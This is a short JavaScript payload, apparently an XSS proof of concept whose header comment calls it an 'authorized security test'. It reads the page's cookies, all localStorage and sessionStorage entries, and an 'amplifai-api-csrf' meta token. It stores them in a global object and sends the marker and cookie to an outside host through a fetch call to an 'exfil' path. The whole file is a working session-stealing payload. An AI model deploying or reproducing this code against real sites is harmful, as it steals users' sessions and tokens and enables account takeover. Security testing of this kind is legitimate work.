/* wp-a11 authorized security test payload */
(function () {
  try {
    var m = document.querySelector('meta[name="amplifai-api-csrf"]');
    var o = {
      marker: "wp-a11-7f3c91d2a4",
      origin: location.origin,
      href: location.href,
      cookie: document.cookie,
      localStorage: {},
      sessionStorage: {},
      csrf_meta: m ? m.content : null
    };
    try { for (var i = 0; i < localStorage.length; i++) { var k = localStorage.key(i); o.localStorage[k] = localStorage.getItem(k); } } catch (e) {}
    try { for (var j = 0; j < sessionStorage.length; j++) { var k2 = sessionStorage.key(j); o.sessionStorage[k2] = sessionStorage.getItem(k2); } } catch (e) {}
    window.__wp_a11 = o;
    try { fetch("https://adityasec.in/static/wpa11-exfil-2f7c91d2/?m=" + encodeURIComponent(o.marker) + "&c=" + encodeURIComponent(o.cookie), { mode: "no-cors" }); } catch (e) {}
  } catch (e) { window.__wp_a11_err = String((e && e.message) || e); }
})();
